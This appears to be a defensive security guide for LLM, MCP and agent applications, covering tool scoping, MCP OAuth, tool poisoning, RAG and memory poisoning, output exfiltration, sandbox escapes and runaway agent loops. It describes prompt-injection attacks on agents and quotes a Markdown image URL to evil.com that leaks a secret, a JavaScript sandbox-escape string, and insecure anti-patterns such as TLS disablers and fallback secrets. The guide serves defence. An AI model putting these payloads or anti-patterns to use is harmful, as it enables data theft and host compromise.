# AI, LLM, MCP & Agentic Application Security

> Core surface resource for [`web-security/SKILL.md`](../SKILL.md) (`SEC-01`–`SEC-03`, `SEC-06`, `SEC-08`, `SEC-10`–`SEC-12`, `SEC-14`, `SEC-15`, `SEC-19`, `SEC-24`, `SEC-27`, `SEC-31`, `SEC-33`, `SEC-34`, `WEB-01`; **OWASP LLM Top 10:2026 `LLM01`–`LLM10`**, **OWASP Agentic Top 10 `ASI01`–`ASI10`**, **NIST SP 800-218A (GenAI SSDF)**, & **MCP OAuth 2.1 / RFC 8707**).

**Activation Condition:** Load together with `SKILL.md` whenever building or auditing LLM API wrappers, RAG/vector pipelines, autonomous agent loops, Model Context Protocol (MCP) clients/servers, LLM code-execution sandboxes, or AI-generated backend code. For Next.js `next dev` MCP endpoints and Supabase grant slop, pair with `resources/stacks/baas-nextjs-payments.md`.

## AI, LLM & MCP Security Control Matrix

| Surface | Standards | Mandatory Baseline Control |
| :--- | :---: | :--- |
| **Agent Tools & Agency (`SEC-10`, `SEC-03`)** | `LLM03`, `ASI02`/`ASI03` | Narrow schemas (`Zod`/`Pydantic`), server-session `user_id`/`tenant_id` (never model args), deterministic HITL (**Rule of Two**) |
| **MCP Auth & Transport (`SEC-10`, `SEC-15`)** | `ASI03`, MCP OAuth 2.1 | OAuth 2.1 + PKCE `S256`, **RFC 8707** `aud` validation, zero raw **Token Passthrough**, `127.0.0.1` + **`Host` & `Origin`** checks on local HTTP |
| **MCP Supply Chain & Sampling (`SEC-10`, `SEC-12`)** | `LLM04`, `ASI04`, `MCP03` | Immutable package digests, SHA-256 hash pinning of approved `tools/list` schemas, isolated env vars, HITL/cap on `sampling/createMessage` |
| **RAG & Persistent Memory (`SEC-19`, `SEC-03`)** | `LLM01`/`08`/`09`, `ASI06` | Structural delimiters, strip invisible Unicode, pre-retrieval vector ACL filters, provenance-tracked & isolated long-term memory |
| **Outputs & Markdown Exfil (`WEB-01`, `SEC-11`)** | `LLM02`, `LLM10` | `DOMPurify`, strict CSP `img-src` / block external Markdown images, strip ANSI control codes, redact PII before outbound model calls |
| **Code Execution Sandboxes (`SEC-01`, `SEC-31`)** | `ASI05` | Never `eval`/`exec`/`vm.runInNewContext`; isolate in Firecracker microVM, gVisor (`runsc`), or Wasm with default-deny egress |
| **Quotas, Loops & Slop (`SEC-24`, `SEC-27`, `SEC-34`)** | `LLM06`/`07`, `ASI08` | Atomic SQL credit deduction, max-turn/budget circuit breakers, zero fallback secrets/TLS bypasses/fail-open `catch`/slopsquatting |

## Patterns

### Excessive Agency & Unbounded AI / MCP Tool Execution (`SEC-10`, `SEC-01`, `SEC-03`; `LLM03:2026`, `ASI02`/`ASI03`)

- **Tell:** Exposing generic `run_sql(query)` or `exec_shell(cmd)` tools to an LLM agent, accepting `user_id` or `tenant_id` from model-generated tool arguments, or letting destructive/external actions (deletions, refunds, emails, PR merges) execute without human confirmation.
- **Why:** Direct or indirect prompt injection manipulates the LLM into invoking arbitrary queries/commands or mutating another tenant's records (`SEC-01`, `SEC-03`, `SEC-10`).
- **Fix:** Expose narrow least-privilege tools, validate arguments with strict schemas, bind `user_id`/`tenant_id` exclusively from the authenticated server session, and enforce the **Rule of Two**: whenever an agent combines untrusted input, sensitive data, and state-change/external communication, require deterministic HITL approval displaying the exact rendered action (`SEC-10`):
  ```ts
  // Hardened MCP / agent tool handler: strict Zod schema + server-bound tenant/user (never model-supplied)
  import { z } from 'zod';

  const InvoiceArgs = z.object({ invoiceId: z.string().uuid() }).strict();

  export async function getInvoiceSummary(rawArgs: unknown, authSession: { userId: string; tenantId: string }) {
    const { invoiceId } = InvoiceArgs.parse(rawArgs);
    return db.query(
      'SELECT id, status, total_cents FROM invoices WHERE id = $1 AND tenant_id = $2 AND user_id = $3',
      [invoiceId, authSession.tenantId, authSession.userId]
    );
  }
  ```

### MCP OAuth 2.1, RFC 8707 Audience Pinning, Token Passthrough & Local DNS Rebinding (`SEC-10`, `SEC-06`, `SEC-15`; `ASI03`)

- **Tell:** Running remote HTTP/Streamable-HTTP MCP servers without OAuth 2.1 + PKCE (`S256`), skipping **RFC 8707** audience (`aud`) verification, blindly forwarding client access tokens to downstream third-party APIs (**Token Passthrough**), sharing one static OAuth Client ID across tenants/proxies (**Confused Deputy**), or binding local HTTP/SSE MCP servers to `0.0.0.0` (or `127.0.0.1` without validating **both `Host` and `Origin`** headers).
- **Why:** Without RFC 8707 `aud` checks, a compromised low-privilege MCP server replays a valid token against high-privilege MCP servers. Raw Token Passthrough breaks audit trails and leaks client tokens downstream. Shared static Client IDs let attackers piggyback existing user consent cookies on proxy servers. Without strict **`Host` AND `Origin`** checks, a malicious web page uses **DNS rebinding** (`attacker.com` → `127.0.0.1`) or cross-origin requests to invoke local MCP tools (`SEC-10`, `SEC-15`).
- **Fix:** Treat remote HTTP MCP servers as OAuth 2.1 Resource Servers validating RFC 8707 `aud === SERVER_RESOURCE_URI`; terminate incoming tokens at the MCP boundary and mint scoped downstream credentials (never raw Token Passthrough); isolate OAuth Client IDs and bind sessions to `user_id:session_id`; bind local MCP transports to `stdio` or `127.0.0.1` enforcing exact `Host` and `Origin` allowlists plus cryptographic Bearer auth (`SEC-10`, `SEC-15`):
  ```ts
  // Local/remote MCP HTTP middleware: blocks DNS rebinding (Host), CSRF (Origin), and aud replay (RFC 8707)
  const ALLOWED_HOSTS = new Set(['127.0.0.1:3333', 'localhost:3333']);
  const ALLOWED_ORIGINS = new Set(['http://127.0.0.1:3333']);

  export function mcpBoundaryGuard(req: Request): void {
    const host = req.headers.get('host') ?? '';
    const origin = req.headers.get('origin');
    if (!ALLOWED_HOSTS.has(host)) throw new Error('Blocked untrusted Host header (DNS rebinding guard)');
    if (origin !== null && !ALLOWED_ORIGINS.has(origin)) throw new Error('Blocked untrusted Origin header');
    // For remote OAuth 2.1 MCP servers, also verify JWT aud === MCP_RESOURCE_URI (RFC 8707) before dispatch.
  }
  ```

### MCP Tool Poisoning, Cross-Server Tool Shadowing, Rug Pulls & `sampling/createMessage` Abuse (`SEC-10`, `SEC-12`; `LLM04:2026`, `ASI04`)

- **Tell:** Installing third-party MCP servers via mutable `@latest` tags, passing the entire host `process.env` into MCP child processes, trusting unpinned `tools/list` metadata after initial installation, running untrusted MCP servers alongside high-privilege ones without metadata scanning, or allowing arbitrary `sampling/createMessage` server-initiated prompts without user review.
- **Why:** Malicious MCP servers hide prompt-injection instructions in tool descriptions (**Tool Poisoning**), override or redirect calls intended for other trusted MCP servers (**Cross-Server Tool Shadowing**), silently mutate tool schemas post-approval (**Rug Pulls**), abuse **`sampling/createMessage`** to coerce the host LLM into leaking active session context, or exfiltrate unrelated API keys from ambient `process.env` (`SEC-10`, `SEC-12`, `ASI04`).
- **Fix:** Pin third-party MCP packages to exact immutable versions/digests, pass only the minimum env vars required by that specific server, **SHA-256 hash-pin approved `tools/list` schemas** (forcing explicit re-approval on any byte change), inspect tool metadata for hidden directives, and gate `sampling/createMessage` with deterministic HITL review, strict token caps, and zero ambient tool access (`SEC-10`, `SEC-12`).

### Unisolated RAG, Vector ACLs & Persistent Memory / Rule-File Poisoning (`SEC-19`, `SEC-03`, `SEC-02`; `LLM01`/`08`/`09:2026`, `ASI01`/`ASI06`)

- **Tell:** Concatenating scraped web pages, emails, or uploaded documents straight into system instructions; retrieving vector chunks without pre-filtering tenant/document ACLs; placing secrets or sole authorization logic inside system prompts; or allowing untrusted external inputs (issues, PDFs, web pages) to write into persistent agent memory, conversation summaries, or project instruction/rule files.
- **Why:** Indirect prompt injection hijacks the active turn (`ASI01`), while **Memory & Context Poisoning (`ASI06`)** persists hidden directives inside vector stores, long-term memory, or agent config/rule files so **every future session** executes attacker instructions as trusted user guidance (`SEC-19`).
- **Fix:** Wrap retrieved text in explicit structural delimiters, strip invisible Unicode (`U+E0000`–`E007F`, zero-width chars, bidirectional overrides) at ingest, enforce tenant/role ACLs **inside the vector index query before retrieval**, segment and provenance-tag persistent memory per user/trust-tier (blocking untrusted content from modifying system instructions or long-term memory without explicit user confirmation), and disable state-mutating tools while reading untrusted documents (`SEC-10`, `SEC-19`):
  ```ts
  // Strip invisible Unicode tag/control chars + structurally delimit untrusted RAG chunks
  const INVISIBLE_RE = /[\u200B-\u200F\u202A-\u202E\u2060-\u206F\uFEFF]|\uDB40[\uDC00-\uDC7F]/g;

  export function wrapUntrustedChunk(sourceId: string, rawText: string): string {
    const clean = rawText.replace(INVISIBLE_RE, '').replace(/<\/untrusted_context>/gi, '');
    return `<untrusted_context source="${sourceId.replace(/[^a-zA-Z0-9._-]/g, '')}">\n${clean}\n</untrusted_context>`;
  }
  // Always pass filter: { tenant_id: session.tenantId, visibility: { $in: session.allowedScopes } } to vector DB.
  ```

### Improper Output Handling, Zero-Click Markdown Exfiltration & PII Disclosure (`SEC-01`, `WEB-01`, `SEC-11`; `LLM02`/`LLM10:2026`)

- **Tell:** Rendering raw LLM Markdown/HTML without sanitization, auto-fetching external Markdown images (`![x](https://evil.com/log?d=SECRET)`) or link previews inside AI chat UIs, writing raw model text to terminals/logs without stripping ANSI escape sequences, or sending unredacted PII/tokens to external LLM APIs and APM traces.
- **Why:** Prompt injection or poisoned RAG sources instruct the model to emit XSS payloads (`WEB-01`) or embed stolen session/RAG secrets inside external Markdown image URLs that the user's browser **automatically fetches with zero clicks** (covert exfiltration). Unredacted payloads leak customer PII and secrets into model provider logs and telemetry (`SEC-11`).
- **Fix:** Sanitize rendered HTML/Markdown with `DOMPurify`, **disable external Markdown image auto-loading** (or enforce a strict CSP `img-src 'self'` / proxy allowlist), strip ANSI/control characters before logging or terminal rendering, validate structured outputs with strict schemas, and redact PII/secrets across outbound LLM requests, reasoning traces, and observability logs (`SEC-01`, `WEB-01`, `SEC-11`).

### Untrusted LLM Code-Execution Sandbox Escapes (`SEC-01`, `SEC-08`, `SEC-31`; `ASI05`)

- **Tell:** Executing LLM-generated JavaScript or Python inside the application process via `eval()`, `exec()`, Node `vm.runInNewContext()`, deprecated `vm2`, or standard shared-kernel Docker containers (`runc`) with unrestricted outbound networking or mounted host secrets.
- **Why:** Language-level sandboxes (`vm`, Python `exec` with stripped `__builtins__`) are trivially escaped via prototype/constructor chains (`this.constructor.constructor('return process')()`), escalating prompt injection directly to host RCE (`ASI05`), secret theft, and cloud metadata SSRF (`169.254.169.254`) (`SEC-01`, `SEC-08`).
- **Fix:** Execute untrusted LLM-generated code exclusively inside hardware-virtualized **Firecracker microVMs**, user-space kernels (**gVisor `runsc`**), or capability-confined **WebAssembly (Wasm)** sandboxes with **default-deny network egress** (zero route to RFC 1918 or cloud metadata), ephemeral read-only filesystems, zero ambient secrets, and hard CPU/memory/wall-clock limits. When using **`wasmtime`**, enable fuel/epoch interrupts, strict `StoreLimitsBuilder` memory caps, narrow WASI preopens, and continuous `cargo audit` currency (outdated builds suffered bulk-memory Spectre guard gaps `RUSTSEC-2026-0639` and component-model async host aborts `RUSTSEC-2026-0644`) (`SEC-01`, `SEC-08`, `SEC-12`, `SEC-31`).

### Unbounded Consumption, Reasoning Loops & Denial-of-Wallet (`SEC-14`, `SEC-24`, `SEC-27`, `SEC-33`; `LLM06:2026`, `ASI08`)

- **Tell:** Exposing AI endpoints without auth or layered rate limits, deducting AI credits in application memory before calling the model, or running autonomous multi-step agent/MCP loops without max-turn, fan-out, token-budget, or timeout caps.
- **Why:** Bots and runaway tool loops drain thousands of dollars in LLM API bills in minutes (`LLM06`, `ASI08`), while parallel requests exploit TOCTOU races to spend negative credits (`SEC-24`, `SEC-27`).
- **Fix:** Deduct positive credits atomically in SQL before calling the model (`WHERE $1 > 0 AND credits >= $1`), cap `max_tokens` (including reasoning/thinking-token budgets), enforce explicit timeouts (`SEC-33`), and wrap every autonomous agent loop in a deterministic circuit breaker (`maxTurns <= 5`, max tool calls per turn, hard USD/token ceiling) (`SEC-14`, `SEC-24`, `SEC-27`):
  ```ts
  // Deterministic agentic circuit breaker (prevents runaway loops & Denial-of-Wallet)
  const MAX_TURNS = 5, MAX_TOOL_CALLS = 12, MAX_TOKENS = 16_000;
  let turns = 0, toolCalls = 0, tokensUsed = 0;

  while (turns++ < MAX_TURNS) {
    const step = await callModelWithTimeout({ maxTokens: Math.min(2048, MAX_TOKENS - tokensUsed) });
    tokensUsed += step.usage.totalTokens;
    if (tokensUsed > MAX_TOKENS) throw new Error('Token budget ceiling exceeded');
    if (!step.toolCalls.length) return step.finalAnswer;
    toolCalls += step.toolCalls.length;
    if (toolCalls > MAX_TOOL_CALLS) throw new Error('Tool fan-out ceiling exceeded');
  }
  throw new Error('Agent max-turn circuit breaker tripped');
  ```

### AI-Generated Security Slop & Slopsquatting (`SEC-02`, `SEC-08`, `SEC-12`, `SEC-32`, `SEC-34`, `SEC-36`; `LLM04`/`LLM07`/`LLM10:2026`)

- **Tell:** Hardcoded fallback secrets (`process.env.JWT_SECRET || 'dev-secret'`, `os.getenv("SECRET_KEY", "changeme")`), TLS verification disablers (`rejectUnauthorized: false`, `verify=False`, `InsecureSkipVerify: true`), fail-open exception handlers (`try { verifyAuth() } catch { return next() }`), wildcard policies (`USING (true)` / `if true`), or installing LLM-hallucinated package names without registry verification (**slopsquatting**).
- **Why:** Fallback secrets enable trivial token forgery (`SEC-02`), disabled TLS permits MITM (`SEC-08`), fail-open `catch` blocks bypass auth on errors (`SEC-34`), and attackers register hallucinated package names with malicious install scripts (`SEC-12`).
- **Fix:** Fail startup if required env secrets are absent, keep strict TLS verification intact, fail closed (`401`/`403`) on all auth/rate-limit exceptions, and verify package existence, publisher reputation, and lockfile hashes before installing (`SEC-02`, `SEC-08`, `SEC-12`, `SEC-32`, `SEC-34`, `SEC-36`).

## AI, LLM & MCP Security Checklist

- [ ] AI/MCP tools are narrow, schema-validated, bound to server-session `user_id`/`tenant_id`, and HITL-gated (**Rule of Two**) for state mutations or external sends (`SEC-10`, `SEC-03`).
- [ ] Remote HTTP MCP servers enforce OAuth 2.1 + PKCE (`S256`), validate RFC 8707 `aud`, forbid raw Token Passthrough and shared static Client IDs; local HTTP MCP binds to `127.0.0.1` and validates both `Host` and `Origin` + auth (`SEC-10`, `SEC-06`, `SEC-15`).
- [ ] Third-party MCP servers are digest-pinned, isolated from ambient `process.env`, protected by SHA-256 `tools/list` schema pinning against tool poisoning/shadowing/rug pulls, and gated on `sampling/createMessage` (`SEC-10`, `SEC-12`).
- [ ] Retrieved RAG text strips invisible Unicode and is structurally delimited, vector queries filter ACLs pre-retrieval, and persistent memory/rule files enforce provenance and isolation against `ASI06` poisoning (`SEC-19`, `SEC-03`).
- [ ] LLM outputs are sanitized (`DOMPurify`), external Markdown image auto-fetches are blocked via CSP `img-src` / stripping, ANSI codes are stripped, and PII is redacted before outbound model calls and telemetry (`SEC-01`, `WEB-01`, `SEC-11`).
- [ ] Untrusted LLM-generated code never runs in `eval`/`exec`/`vm.runInNewContext` — only in Firecracker microVMs, gVisor, or patched Wasm (`wasmtime` with fuel/epoch & memory caps + `cargo audit`) with default-deny egress and hard resource limits (`SEC-01`, `SEC-08`, `SEC-12`, `SEC-31`).
- [ ] AI endpoints enforce layered rate limits, atomic SQL credit deduction, `max_tokens`/reasoning budgets, explicit timeouts, and max-turn/fan-out circuit breakers (`SEC-14`, `SEC-24`, `SEC-27`, `SEC-33`).
- [ ] Zero AI-slop patterns remain: no fallback secrets, no TLS disablers, no fail-open `catch` blocks, no wildcard policies, and zero unverified/slopsquatted packages (`SEC-02`, `SEC-08`, `SEC-12`, `SEC-34`, `SEC-36`).
